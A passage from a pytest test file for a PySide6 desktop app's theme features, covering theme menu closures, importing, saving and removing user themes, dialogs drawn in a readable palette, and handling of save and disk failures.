    `lambda: self.set_theme(name)` closing over the loop variable makes every
    entry select the LAST theme — the exact bug that shipped on the row
    buttons once already. With one row, or with one menu entry checked, it
    reads as fine. Every entry is triggered and each must select ITSELF.
    """
    window = themed_window(qtbot, built)

    for name, action in window._theme_actions.items():
        action.trigger()
        # The ID, for every entry: that is the closure claim exactly — this
        # entry passed its OWN name to `set_theme` — and it is the only form
        # that covers `follow-system`, which selects a palette it does not name
        # and so has no `THEMES` entry to be compared against.
        assert window._theme_id == name, f"{name} selected something else"
        expected = THEMES.get(name, window._theme)
        assert window._theme is expected, f"{name} rendered another palette"
        for row in rows_of(window):
            assert row._theme is expected, f"{name} did not reach every row"


def test_a_swap_moves_the_glyph_colour_and_not_only_the_word(qtbot, built) -> None:
    """LWSM-1111 named this as the live edge the day the palette could change.

    `update_from` short-circuits on an unchanged `RowView` and that guard
    caches `_glyph_color`, so a swap would restyle the state WORD through the
    new style sheet while the painted glyph kept the old palette's colour. The
    `RowView` is deliberately not touched between the two reads — that is the
    condition the guard fires on.
    """
    window = themed_window(qtbot, built)
    window.set_theme("ledger")
    before = [row._glyph_color.name() for row in rows_of(window)]

    window.set_theme("emerald")

    after = [row._glyph_color.name() for row in rows_of(window)]
    assert before != after
    for row, colour in zip(rows_of(window), after, strict=True):
        assert colour == THEMES["emerald"].state_color(row._view.status).name()


def test_the_swap_reaches_the_application_palette_not_only_the_window(
    qtbot, built
) -> None:
    """LWSM-1118: `setStyleSheet` installs QStyleSheetStyle, which re-resolves
    every descendant's palette from the APPLICATION palette — so a
    `self.setPalette` themes the window frame and nothing inside it. The
    switch has to apply it where `__init__` applies it."""
    window = themed_window(qtbot, built)

    window.set_theme("highcontrast-dark")

    app = QApplication.instance()
    assert app is not None
    expected = THEMES["highcontrast-dark"]
    assert app.palette().color(QPalette.ColorRole.Window).name() == expected.window
    assert expected.state_running in window.styleSheet()


def test_the_window_puts_the_outline_style_on_the_application(qtbot, built) -> None:
    """LWSM-1337 / LWSM-1349: the outlines and the thick ring are painted by
    `OutlineStyle`, so a window that never installs it shows Fusion's
    near-invisible outline and 1 px ring, and every rendered test in
    `test_theme.py` would still pass, since each installs it for itself.

    Plain Fusion first: the style lives on the application for the whole
    session, so without the reset an earlier test would satisfy this one.
    """
    from PySide6.QtWidgets import QStyleFactory

    from lwsm.outline import OutlineStyle

    app = QApplication.instance()
    assert app is not None
    app.setStyle(QStyleFactory.create("Fusion"))
    assert not isinstance(app.style(), OutlineStyle)

    themed_window(qtbot, built)

    assert isinstance(app.style(), OutlineStyle)


def test_the_choice_is_handed_to_the_saver(qtbot, built) -> None:
    """The seam exists so a test cannot write to the developer's own
    ~/.config. `build_window` injects the real one."""
    saved: list[str] = []
    window = themed_window(qtbot, built, save=saved.append)

    window._theme_actions["mint"].trigger()

    assert saved == ["mint"]


def test_a_save_failure_is_reported_and_does_not_undo_the_switch(qtbot, built) -> None:
    """A settings file that cannot be written must not undo a switch the user
    can already see happen — but it must not be silent either, or the choice
    quietly fails to survive the next start."""

    def refuse(_theme_id: str) -> None:
        raise SettingsError("read-only file system")

    window = themed_window(qtbot, built, save=refuse)

    window.set_theme("graphite")

    assert window._theme is THEMES["graphite"]
    for row in rows_of(window):
        assert row._theme is THEMES["graphite"]
    assert "read-only file system" in message_of(window)


# --- LWSM-1630: the user's own themes -----------------------------------------


class ThemeSeams:
    """The themes folder, both choosers and the question, recording each call.

    `drawn` is what was on screen as each was asked: the palette's window
    colour and the style sheet."""

    def __init__(self, folder: Path, *, to_open=None, to_save=None, answer=True):
        self.store = ThemeStore(folder)
        self.to_open = to_open
        self.to_save = to_save
        self.answer = answer
        self.questions: list = []
        self.drawn: list[tuple[str, str]] = []
        # "chooser" or "question": the next one asked raises, once.
        self.raises_at = ""
        self.window: MainWindow | None = None

    def _asked(self, result, kind: str = "chooser"):
        assert self.window is not None
        colour = QApplication.palette().color(QPalette.ColorRole.Window).name()
        self.drawn.append((colour, self.window.styleSheet()))
        if self.raises_at == kind:
            self.raises_at = ""
            raise TypeError("a bug")
        return result

    def _ask(self, question) -> bool:
        self.questions.append(question)
        return self._asked(self.answer, "question")

    def failure(self) -> str:
        """The last dialog's whole text; it must be one with only a way out."""
        question = self.questions[-1]
        assert question.accept is None
        return "\n".join((question.heading, *question.lines))

    def kwargs(self) -> dict:
        return {
            "theme_store": self.store,
            "choose_theme_to_open": lambda: self._asked(self.to_open),
            "choose_theme_to_save": lambda: self._asked(self.to_save),
            "ask_theme": self._ask,
        }


def own_theme_window(qtbot, built, seams: ThemeSeams, save=None, **kwargs):
    seams.window = themed_window(qtbot, built, save, **kwargs, **seams.kwargs())
    return seams.window


def theme_entries(window: MainWindow) -> list[str]:
    return [action.text() for action in window._theme_menu.actions()]


def looks_like(window: MainWindow, theme: Theme) -> bool:
    drawn = QApplication.palette().color(QPalette.ColorRole.Window).name()
    return (drawn, window.styleSheet()) == (theme.window, theme.style_sheet())


MIDNIGHT = THEMES[DEFAULT_THEME]


def test_an_imported_theme_is_kept_listed_and_put_to_use(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1630 § 4.8: a readable new theme asks nothing, and the message says
    how to go back and what was ignored."""
    saved: list[str] = []
    file = write_json(tmp_path / "in.json", recoloured(glow="#ffffff"))
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file))
    window = own_theme_window(qtbot, built, seams, saved.append)
    theme = theme_of(harbour())

    window._import_theme_action.trigger()

    assert seams.questions == []
    assert ThemeStore(tmp_path / "themes").themes == {theme.theme_id: theme}
    assert saved == [theme.theme_id]
    assert looks_like(window, imported_theme(theme))
    assert all(row._theme == imported_theme(theme) for row in rows_of(window))
    assert window._theme_actions[theme.theme_id].isChecked()
    message = message_of(window)
    assert "“Harbour” is now in use" in message
    assert "Ctrl+Shift+T goes back to Midnight" in message
    assert "“glow”" in message

    # The same file again changes nothing, so it asks nothing either.
    window._import_theme_action.trigger()
    assert seams.questions == []
    assert theme_entries(window).count("Harbour") == 1


def test_the_menu_lists_imported_themes_light_before_dark(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1630 § 4.7."""
    seams = ThemeSeams(tmp_path / "themes")
    for name, is_dark in (("Zinc", False), ("Ash", True), ("coal", True)):
        seams.store.save(theme_of(harbour(name=name, is_dark=is_dark)))
    window = own_theme_window(qtbot, built, seams)

    assert theme_entries(window)[-12:] == [
        THEMES["highcontrast-dark"].label,
        "",
        "Zinc",
        "Ash",
        "coal",
        "",
        "&Import a theme...",
        "&Save this theme as a file...",
        "&Remove a theme",
        "&How to make a theme",
        "",
        "&Back to Midnight",
    ]
    removable = window._remove_theme_menu.actions()
    assert [action.text() for action in removable] == ["Ash", "coal", "Zinc"]


def test_nothing_to_remove_is_not_offered(qtbot, built, tmp_path) -> None:
    window = own_theme_window(qtbot, built, ThemeSeams(tmp_path / "themes"))

    assert not window._remove_theme_menu.menuAction().isEnabled()


@pytest.mark.parametrize(
    ("document", "fragment"),
    [
        (recoloured(accent="gold"), "“accent”"),
        (harbour(name="midNIGHT"), "“midNIGHT” is the name of a theme that comes"),
        (fog(), None),
    ],
    ids=["refused", "built-in name", "hard to read"],
)
def test_a_refused_or_cancelled_import_changes_nothing(
    qtbot, built, tmp_path, document: dict, fragment: str | None
) -> None:
    """LWSM-1630 INV-3. Dies on saving before the question."""
    saved: list[str] = []
    file = write_json(tmp_path / "in.json", document)
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file), answer=False)
    window = own_theme_window(qtbot, built, seams, saved.append)
    before = theme_entries(window)

    window._import_theme_action.trigger()

    assert len(seams.questions) == 1
    if fragment is not None:
        assert seams.questions[0].accept is None, "a refusal offered a way on"
        assert fragment in seams.questions[0].lines[0]
    assert not (tmp_path / "themes").exists()
    assert theme_entries(window) == before
    assert window.theme_id() == DEFAULT_THEME
    assert saved == []
    assert message_of(window) == ""


def test_an_unreadable_theme_can_still_be_imported(qtbot, built, tmp_path) -> None:
    """LWSM-1630 INV-7, the window's half: warned, and never refused."""
    saved: list[str] = []
    file = write_json(tmp_path / "in.json", fog())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file), answer=True)
    window = own_theme_window(qtbot, built, seams, saved.append)
    theme = theme_of(fog())

    window._import_theme_action.trigger()

    assert len(seams.questions) == 1
    assert saved == [theme.theme_id]
    assert theme.theme_id in seams.store.themes
    assert looks_like(window, imported_theme(theme))


def test_replacing_a_theme_asks_first(qtbot, built, tmp_path) -> None:
    """LWSM-1630 § 4.8 step 4, on a readable theme, so only the replacement asks."""
    # The name as the menu shows it, whatever case the new file writes it in.
    changed = harbour(name="HARBOUR", is_dark=False)
    file = write_json(tmp_path / "in.json", changed)
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file), answer=False)
    old = theme_of(harbour())
    seams.store.save(old)
    window = own_theme_window(qtbot, built, seams)

    window._import_theme_action.trigger()

    assert seams.questions[0].lines == (
        "It replaces the theme “Harbour” you already have.",
    )
    assert seams.store.themes == {old.theme_id: old}

    seams.answer = True
    window._import_theme_action.trigger()

    assert seams.store.themes == {old.theme_id: theme_of(changed)}
    assert window._theme == imported_theme(theme_of(changed))


def test_a_theme_file_nobody_knows_of_is_not_replaced_unasked(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1630 § 4.8 step 3: refused at start, so only the folder has it."""
    theme = theme_of(harbour())
    folder = tmp_path / "themes"
    folder.mkdir()
    (folder / theme.file_name).write_text("{ my own work", encoding="utf-8")
    file = write_json(tmp_path / "in.json", harbour())
    seams = ThemeSeams(folder, to_open=str(file), answer=False)
    window = own_theme_window(qtbot, built, seams)

    window._import_theme_action.trigger()

    assert theme.file_name in seams.questions[0].lines[0]
    assert "may be your only copy" in seams.questions[0].lines[0]
    assert (folder / theme.file_name).read_text(encoding="utf-8") == "{ my own work"


@pytest.mark.parametrize("why", ["full", "disk"])
def test_a_theme_that_cannot_be_kept_is_not_used(
    qtbot, built, tmp_path, monkeypatch, why: str
) -> None:
    """LWSM-1630 § 4.8 step 5, said in a dialog drawn in Midnight: the theme in
    use here cannot be read, and the banner is drawn in it."""
    file = write_json(tmp_path / "in.json", harbour())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file))
    active = theme_of(fog())
    seams.store.save(active)
    window = own_theme_window(qtbot, built, seams)
    window.set_theme(active.theme_id)
    if why == "full":
        for number in range(themefile.MAX_STORED_THEMES - 1):
            seams.store.save(theme_of(harbour(name=f"Theme {number}")))
        expected = "Remove one first, under Settings > Theme > Remove a theme."
    else:

        def full(*_args, **_kwargs) -> None:
            raise configfile.ConfigFileError("the disk is full")

        monkeypatch.setattr(themefile, "write_atomically", full)
        expected = "the disk is full"

    window._import_theme_action.trigger()

    assert "The theme was not imported" in seams.failure()
    assert expected in seams.failure()
    assert seams.drawn == [(MIDNIGHT.window, MIDNIGHT.style_sheet())] * 2
    assert message_of(window) == ""
    assert window.theme_id() == active.theme_id
    assert looks_like(window, imported_theme(active))


def test_a_theme_kept_but_not_made_durable_is_used_and_said(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1630 § 4.8 step 5."""

    def written(path: Path, data: bytes, **_kwargs) -> None:
        path.parent.mkdir()
        path.write_bytes(data)
        raise configfile.ConfigFileNotDurable("the disk may not have it yet")

    monkeypatch.setattr(themefile, "write_atomically", written)
    file = write_json(tmp_path / "in.json", harbour())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file))
    window = own_theme_window(qtbot, built, seams)

    window._import_theme_action.trigger()

    assert window.theme_id() == theme_of(harbour()).theme_id
    assert "may not survive a crash" in message_of(window)


def test_an_import_whose_choice_cannot_be_saved_says_both(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1630 § 6: the theme is in use, and the failure is not hidden by the
    message that says so."""

    def refuse(_theme_id: str) -> None:
        raise SettingsError("the disk is full")

    file = write_json(tmp_path / "in.json", harbour())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file))
    window = own_theme_window(qtbot, built, seams, refuse)

    window._import_theme_action.trigger()

    assert "“Harbour” is now in use" in message_of(window)
    assert "the disk is full" in message_of(window)


@pytest.mark.parametrize(
    ("from_dialog", "in_tray"),
    [(False, False), (True, False), (True, True)],
    ids=["window", "port lookup", "port lookup, window in the tray"],
)
def test_one_key_press_brings_a_readable_theme_back(
    qtbot, built, tmp_path, from_dialog: bool, in_tray: bool
) -> None:
    """LWSM-1630 INV-8: with every colour the same and no menu open. Qt ignores
    a shortcut whose widgets are all hidden, so the port lookup, which stays open
    while the window is in the tray, carries it too."""
    saved: list[str] = []
    seams = ThemeSeams(tmp_path / "themes")
    theme = theme_of(fog())
    seams.store.save(theme)
    window = own_theme_window(
        qtbot, built, seams, saved.append, theme_id=theme.theme_id
    )
    window.set_theme(theme.theme_id)
    assert looks_like(window, imported_theme(theme))
    saved.clear()
    # A test that ran `main` can leave its window open, and Qt gives a key two
    # open windows claim to neither. The app only ever has one.
    for leftover in QApplication.topLevelWidgets():
        leftover.hide()
    window.show()
    target = window
    pressed = window
    if from_dialog:
        window._open_port_lookup()
        target = window._port_lookup
        pressed = target._port
    if in_tray:
        window.set_hides_to_tray(True)
        window.close()
        assert not window.isVisible() and target.isVisible()
    with qtbot.waitActive(target):
        target.activateWindow()
    if from_dialog:
        pressed.setFocus()

    qtbot.keyClick(
        pressed,
        Qt.Key.Key_T,
        Qt.KeyboardModifier.ControlModifier | Qt.KeyboardModifier.ShiftModifier,
    )

    assert window.theme_id() == DEFAULT_THEME
    assert looks_like(window, MIDNIGHT)
    assert saved == [DEFAULT_THEME]
    assert theme.theme_id in window._theme_actions, "the theme left the menu"
    assert window.isVisible() is not in_tray, "the window came out of the tray"


@pytest.mark.parametrize(
    ("job", "outcome", "asked"),
    [
        ("import", "no", 2),
        ("import", "yes", 2),
        ("import", "chooser raises", 2),
        ("import", "question raises", 3),
        ("refused import", "yes", 2),
        ("remove", "no", 1),
        ("remove", "yes", 1),
        ("remove", "question raises", 2),
        ("save", "yes", 1),
        ("save", "chooser raises", 2),
        ("failed save", "yes", 2),
        ("profile", "no", 1),
        ("profile", "yes", 1),
        ("profile", "question raises", 1),
    ],
)
def test_every_theme_question_is_drawn_in_midnight(
    qtbot, built, tmp_path, job: str, outcome: str, asked: int
) -> None:
    """LWSM-1630 INV-9: every chooser, question, refusal and failure. Dies on one
    outside `_in_readable_theme`, and on a restore that an exception skips.
    `asked` counts them, a failure's own dialog included."""
    active, other = theme_of(fog()), theme_of(harbour())
    document = recoloured(accent="gold") if job == "refused import" else fog("Mist")
    saved_file = tmp_path / "saved.json"
    if job == "failed save":
        saved_file = write_json(saved_file, {}) / "under-a-file.json"
    seams = ThemeSeams(
        tmp_path / "themes",
        to_open=str(write_json(tmp_path / "in.json", document)),
        to_save=str(saved_file),
        answer=outcome == "yes",
    )
    seams.store.save(active)
    seams.store.save(other)
    applied: list[bool] = []
    if job == "profile":
        source = write_profile_with(
            tmp_path,
            [{"path": "/srv/a", "name": "a-from-profile"}],
            preferences={"theme": other.theme_id},
            imported_theme=harbour(),
        )
        window, _ = profile_window(
            qtbot,
            built,
            two_rows(),
            tmp_path,
            to_open=str(source),
            apply_profile_extras=lambda _extras, use, _on_disk: (
                applied.append(use) or ""
            ),
            **seams.kwargs(),
        )
        seams.window = window
    else:
        window = own_theme_window(qtbot, built, seams)
    window.set_theme(active.theme_id)
    seams.raises_at = outcome.removesuffix(" raises") if "raises" in outcome else ""
    raises = bool(seams.raises_at)

    expected = active
    if "import" in job:
        window._import_theme_action.trigger()
        if job == "import" and outcome == "yes":
            expected = theme_of(fog("Mist"))
    elif job == "remove":
        window._remove_theme_menu.actions()[1].trigger()
        assert (other.theme_id in seams.store.themes) is (outcome != "yes")
    elif job == "profile":
        window._import_action.trigger()
        if raises:
            assert "an internal error" in message_of(window)
        else:
            qtbot.waitUntil(lambda: applied == [outcome == "yes"], timeout=3000)
    else:
        window._save_theme_action.trigger()
        if job == "save" and not raises:
            assert read_theme(saved_file) == (active, ())

    assert seams.raises_at == "", "the asking that was to raise never happened"
    if raises and job != "profile":
        assert "an internal error, recorded in the log" in seams.failure()
    assert seams.drawn == [(MIDNIGHT.window, MIDNIGHT.style_sheet())] * asked
    assert window.theme_id() == expected.theme_id
    assert looks_like(window, imported_theme(expected))


@pytest.mark.parametrize("comes", [True, False], ids=["into use", "out of use"])
def test_removing_a_theme_goes_by_what_is_in_use_after_the_question(
    qtbot, built, tmp_path, comes: bool
) -> None:
    """LWSM-1640 (15.2). A profile import that finishes while the question is up
    can change the theme in use."""
    seams = ThemeSeams(tmp_path / "themes")
    theme = theme_of(harbour())
    seams.store.save(theme)
    window = own_theme_window(qtbot, built, seams)
    before, after = ("parchment", theme.theme_id)[:: 1 if comes else -1]
    window.set_theme(before)

    def ask(_question) -> bool:
        window.set_theme(after)
        return True

    window._ask_theme = ask
    removal(window, "Harbour").trigger()

    assert theme.theme_id not in seams.store.themes
    assert window.theme_id() == (DEFAULT_THEME if comes else "parchment")


def test_a_broken_theme_dialog_leaves_the_failure_in_the_banner(
    qtbot, built, tmp_path
) -> None:
    """The dialog that says a theme action failed may be what is broken."""
    window = own_theme_window(qtbot, built, ThemeSeams(tmp_path / "themes"))

    def broken(*_args) -> bool:
        raise TypeError("a bug")

    window._ask_theme = broken
    window._choose_theme_to_open = broken

    window._import_theme_action.trigger()

    assert "an internal error, recorded in the log" in message_of(window)


def test_a_question_under_a_built_in_theme_repaints_nothing(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1630 § 4.9: nobody has to be rescued from Parchment."""
    file = write_json(tmp_path / "in.json", fog())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file), answer=False)
    window = own_theme_window(qtbot, built, seams)
    window.set_theme("parchment")

    window._import_theme_action.trigger()

    parchment = THEMES["parchment"]
    assert seams.drawn == [(parchment.window, parchment.style_sheet())] * 2


@pytest.mark.parametrize("before", ["own", "parchment"])
def test_a_theme_that_comes_during_a_question_waits_for_the_answer(
    qtbot, built, tmp_path, before: str
) -> None:
    """LWSM-1630 INV-9 (LWSM-1672, 15.3). A profile import that finished while a
    question was up repainted it, in a theme nobody may be able to read."""
    seams = ThemeSeams(tmp_path / "themes", to_open=str(tmp_path / "in.json"))
    active, comes = theme_of(harbour()), theme_of(fog("Mist"))
    for theme in (active, comes):
        seams.store.save(theme)
    write_json(tmp_path / "in.json", fog())
    window = own_theme_window(qtbot, built, seams)
    window.set_theme(active.theme_id if before == "own" else before)
    readable = MIDNIGHT if before == "own" else THEMES[before]
    during: list[bool] = []

    def ask(_question) -> bool:
        window.set_theme(comes.theme_id)
        during.append(looks_like(window, readable))
        return False

    window._ask_theme = ask
    window._import_theme_action.trigger()

    assert during == [True]
    assert window.theme_id() == comes.theme_id
    assert looks_like(window, imported_theme(comes))


def test_a_desktop_that_turns_dark_during_a_question_is_followed_after_it(
    qtbot, built, tmp_path
) -> None:
    """The stored choice is the same one, so it cannot say that it changed."""
    write_json(tmp_path / "in.json", fog())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(tmp_path / "in.json"))
    dark = [False]
    window = own_theme_window(qtbot, built, seams, theme_id=FOLLOW_SYSTEM, dark=False)
    window._read_dark = lambda: dark[0]
    light = window._theme
    during: list[bool] = []

    def ask(_question) -> bool:
        dark[0] = True
        window.set_theme(FOLLOW_SYSTEM, save=False)
        during.append(looks_like(window, light))
        return False

    window._ask_theme = ask
    window._import_theme_action.trigger()

    assert during == [True]
    assert looks_like(window, MIDNIGHT)


@pytest.mark.parametrize("loaded", [True, False], ids=["loaded", "damaged"])
def test_a_theme_is_not_saved_over_the_project_list(
    qtbot, built, tmp_path, loaded
) -> None:
    """LWSM-1672 (15.4). Export profile refuses it, and this did not. A list that
    failed to load is refused too: it is the one still to be recovered
    (LWSM-1696)."""
    projects = tmp_path / "projects.json"
    projects.write_text("the list", encoding="utf-8")
    seams = ThemeSeams(tmp_path / "themes", to_save=str(projects))
    load = LoadResult([], [], 0, path=projects) if loaded else RegistryError("damaged")

    def no_save(*_args, **_kwargs):
        # The window's own saves of the list are no part of this. A refused one
        # also leaves a damaged load damaged.
        raise RegistryError("not saved")

    window = own_theme_window(
        qtbot,
        built,
        seams,
        load=load,
        projects_file=registry.ProjectsFile(projects, save=no_save),
    )

    window._save_theme_action.trigger()

    assert "the project list or its backup" in seams.failure()
    assert projects.read_text(encoding="utf-8") == "the list"


def test_a_refused_theme_name_is_english_in_the_log_and_translated_on_screen(
    qtbot, built, tmp_path, caplog
) -> None:
    """LWSM-1672 (24.1, 24.3)."""
    file = write_json(tmp_path / "in.json", harbour(name="midNIGHT"))
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file))
    window = own_theme_window(qtbot, built, seams)
    caplog.set_level(logging.INFO, logger="lwsm.mainwindow")

    with in_capitals():
        window._import_theme_action.trigger()
        with pytest.raises(ConfigFileError) as refused:
            window.add_theme(theme_of(harbour(name="midNIGHT")))

    assert "IS THE NAME OF A THEME" in seams.questions[0].lines[0]
    assert "is the name of a theme" in caplog.text
    # In whatever language it is by the time it is drawn.
    assert "is the name of a theme" in drawn(why(refused.value))


@pytest.mark.parametrize("kind", ["restore offer", "message box", "text prompt"])
def test_an_enter_held_down_answers_no_question(
    qtbot, built, monkeypatch, kind: str
) -> None:
    """LWSM-1672 (16.3). Held on what opened the question, it went on to press the
    default button before a word of it was read."""
    window = themed_window(qtbot, built)
    still_open: list[bool] = []

    def hold_enter(dialog: QDialog) -> int:
        dialog.show()
        for where in (dialog, *dialog.findChildren(QWidget)):
            for key in (Qt.Key.Key_Return, Qt.Key.Key_Enter):
                held = QKeyEvent(
                    QEvent.Type.KeyPress,
                    key,
                    Qt.KeyboardModifier.NoModifier,
                    "\r",
                    True,
                )
                QApplication.sendEvent(where, held)
        still_open.append(dialog.isVisible())
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", hold_enter)
    monkeypatch.setattr(QMessageBox, "exec", hold_enter)
    if kind == "restore offer":
        window._ask_dialog(
            Question("Start?", "Start these?", ("a",), "Yes", "No", True)
        )
    elif kind == "message box":
        window._may_replace("/srv/a.json")
    else:
        window._ask_text("Port", "Which port?", "3000")

    assert still_open == [True]


def removal(window: MainWindow, shown: str):
    entries = window._remove_theme_menu.actions()
    return next(action for action in entries if action.text() == shown)


def test_removing_the_theme_in_use_goes_back_to_midnight(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1630 INV-12."""
    saved: list[str] = []
    seams = ThemeSeams(tmp_path / "themes")
    theme = theme_of(harbour())
    seams.store.save(theme)
    window = own_theme_window(qtbot, built, seams, saved.append)
    window.set_theme(theme.theme_id)
    saved.clear()

    removal(window, "Harbour").trigger()

    assert any("using it now" in line for line in seams.questions[0].lines)
    assert not (tmp_path / "themes" / theme.file_name).exists()
    assert saved == [DEFAULT_THEME]
    assert looks_like(window, MIDNIGHT)
    assert theme.theme_id not in window._theme_actions
    assert "Harbour" not in theme_entries(window)
    assert "“Harbour” was removed" in message_of(window)


def test_removing_another_theme_leaves_the_one_in_use(qtbot, built, tmp_path) -> None:
    """LWSM-1630 INV-12."""
    saved: list[str] = []
    seams = ThemeSeams(tmp_path / "themes")
    seams.store.save(theme_of(harbour()))
    kept = theme_of(harbour(name="Kept"))
    seams.store.save(kept)
    window = own_theme_window(qtbot, built, seams, saved.append)
    window.set_theme(kept.theme_id)
    saved.clear()

    removal(window, "Harbour").trigger()

    assert list(seams.store.themes) == [kept.theme_id]
    assert window.theme_id() == kept.theme_id
    assert window._theme_actions[kept.theme_id].isChecked()
    assert saved == []


def in_the_bin() -> list[str]:
    """The names in the desktop's bin, which `conftest` keeps private."""
    folder = Path(os.environ["XDG_DATA_HOME"]) / "Trash" / "files"
    return sorted(path.name for path in folder.iterdir()) if folder.exists() else []


def test_a_broken_theme_file_goes_to_the_bin(qtbot, built, tmp_path) -> None:
    """LWSM-1630 INV-12: listed by its file name, with why it is not used. The
    file may be the user's only copy, so it is not deleted for good."""
    folder = tmp_path / "themes"
    folder.mkdir()
    (folder / "broken.json").write_text("{", encoding="utf-8")
    seams = ThemeSeams(folder)
    saved: list[str] = []
    window = own_theme_window(qtbot, built, seams, saved.append)

    removal(window, "broken.json").trigger()

    question = seams.questions[0]
    assert "typing mistake" in question.lines[0]
    assert "may be your only copy" in question.lines[1]
    assert "stays where it is" not in " ".join(question.lines)
    assert not (folder / "broken.json").exists()
    assert in_the_bin() == ["broken.json"]
    assert not window._remove_theme_menu.menuAction().isEnabled()
    assert saved == [], "it was not the chosen theme's file"


def test_a_file_the_bin_refuses_is_not_deleted(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1630 § 4.11."""

    class NoBin(themefile.QFile):
        def moveToTrash(self) -> bool:
            return False

    monkeypatch.setattr(themefile, "QFile", NoBin)
    folder = tmp_path / "themes"
    folder.mkdir()
    (folder / "broken.json").write_text("{", encoding="utf-8")
    seams = ThemeSeams(folder)
    window = own_theme_window(qtbot, built, seams)

    removal(window, "broken.json").trigger()

    assert "bin did not take 'broken.json', so nothing was deleted" in seams.failure()
    assert (folder / "broken.json").exists()
    assert removal(window, "broken.json").isEnabled()


@pytest.mark.parametrize("chosen_since", [False, True])
def test_removing_the_chosen_themes_broken_file_stops_naming_it(
    qtbot, built, tmp_path, chosen_since: bool
) -> None:
    """LWSM-1630 § 4.11: the settings would name it, and the start-up message
    come back, for ever. A theme chosen since is left alone."""
    theme = theme_of(harbour())
    folder = tmp_path / "themes"
    folder.mkdir()
    (folder / theme.file_name).write_text("{", encoding="utf-8")
    saved: list[str] = []
    window = own_theme_window(
        qtbot, built, ThemeSeams(folder), saved.append, theme_id=theme.theme_id
    )
    if chosen_since:
        window.set_theme("graphite")
    saved.clear()

    removal(window, theme.file_name).trigger()

    assert saved == ([] if chosen_since else [DEFAULT_THEME])
    assert window.theme_id() == ("graphite" if chosen_since else DEFAULT_THEME)


def test_files_past_the_limit_can_be_removed(qtbot, built, tmp_path) -> None:
    """LWSM-1630 § 4.11: the start-up message says to remove some."""
    folder = tmp_path / "themes"
    store = ThemeStore(folder)
    for number in range(themefile.MAX_STORED_THEMES):
        store.save(theme_of(harbour(name=f"Theme {number}")))
    write_json(folder / "zz.json", harbour())
    seams = ThemeSeams(folder)
    window = own_theme_window(qtbot, built, seams)

    removal(window, "zz.json").trigger()

    assert "reads only 20 theme files" in seams.questions[0].lines[0]
    assert in_the_bin() == ["zz.json"]
    assert "zz.json" not in [a.text() for a in window._remove_theme_menu.actions()]


@pytest.mark.parametrize("answer", [True, False], ids=["fails", "cancelled"])
def test_a_theme_not_removed_stays_in_use(
    qtbot, built, tmp_path, monkeypatch, answer: bool
) -> None:
    """LWSM-1630 INV-12. Dies on dropping the theme before its file is gone."""
    seams = ThemeSeams(tmp_path / "themes", answer=answer)
    theme = theme_of(harbour())
    seams.store.save(theme)
    window = own_theme_window(qtbot, built, seams)
    window.set_theme(theme.theme_id)

    def refuse(*_args, **_kwargs) -> None:
        raise PermissionError(13, "Permission denied")

    with monkeypatch.context() as patched:
        patched.setattr(themefile.Path, "unlink", refuse)
        removal(window, "Harbour").trigger()

    if answer:
        assert "Permission denied" in seams.failure()
    assert len(seams.questions) == (2 if answer else 1)
    assert message_of(window) == ""
    assert window.theme_id() == theme.theme_id
    assert looks_like(window, imported_theme(theme))
    assert "Harbour" in theme_entries(window)


def test_saving_writes_the_theme_on_screen(qtbot, built, tmp_path) -> None:
    """LWSM-1630 § 4.12: a bare name gets the suffix Import lists, and Follow
    system saves the theme it resolved to."""
    seams = ThemeSeams(tmp_path / "themes", to_save=str(tmp_path / "mine"))
    window = own_theme_window(qtbot, built, seams, theme_id=FOLLOW_SYSTEM, dark=False)

    window._save_theme_action.trigger()

    theme, notes = read_theme(tmp_path / "mine.json")
    assert notes == ()
    assert theme.name == f"My {window._theme.label}"
    assert theme.colours == window._theme.colours()
    assert str(tmp_path / "mine.json") in message_of(window)

    seams.to_save = str(tmp_path / "mine.json" / "under-a-file.json")
    window._save_theme_action.trigger()
    assert "The theme was not saved" in seams.failure()


def test_the_real_save_dialog_suggests_a_theme_file(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    asked: list[tuple] = []
    window = own_theme_window(qtbot, built, ThemeSeams(tmp_path / "themes"))
    monkeypatch.setattr(
        window, "_pick_json_to_save", lambda *args: asked.append(args) or None
    )

    assert window._pick_theme_to_save() is None

    assert Path(asked[0][1]).name == "lwsm-theme.json"
    assert Path(asked[0][1]).is_absolute()


@pytest.mark.parametrize("opens", [True, False])
def test_the_guide_opens_in_the_browser(qtbot, built, tmp_path, opens: bool) -> None:
    """LWSM-1630 § 4.14."""
    opened: list[str] = []
    seams = ThemeSeams(tmp_path / "themes")
    window = own_theme_window(qtbot, built, seams)
    window._open_url = lambda url: opened.append(url.toString()) or opens

    window._theme_guide_action.trigger()

    assert opened == [mainwindow.THEME_GUIDE_URL]
    assert opened[0].endswith("/blob/main/docs/making-a-theme.md")
    if opens:
        assert seams.questions == []
    else:
        assert mainwindow.THEME_GUIDE_URL in seams.failure()


def test_the_theme_menus_own_letters_are_distinct(qtbot, built, tmp_path) -> None:
    """LWSM-1630 INV-15. Dies on a name passed to the menu as it is."""
    seams = ThemeSeams(tmp_path / "themes")
    seams.store.save(theme_of(harbour(name="Salt & Pepper")))
    window = own_theme_window(qtbot, built, seams)

    texts = [text for text in theme_entries(window) if text]
    letters = [
        letter.lower()
        for text in texts
        for letter in re.findall("&(.)", text.replace("&&", ""))
    ]

    assert sorted(letters) == sorted(set("fisrhb"))
    assert "Salt && Pepper" in texts
    removable = window._remove_theme_menu.actions()
    assert [action.text() for action in removable] == ["Salt && Pepper"]


def test_a_window_closed_during_the_question_keeps_nothing(
    qtbot, built, tmp_path
) -> None:
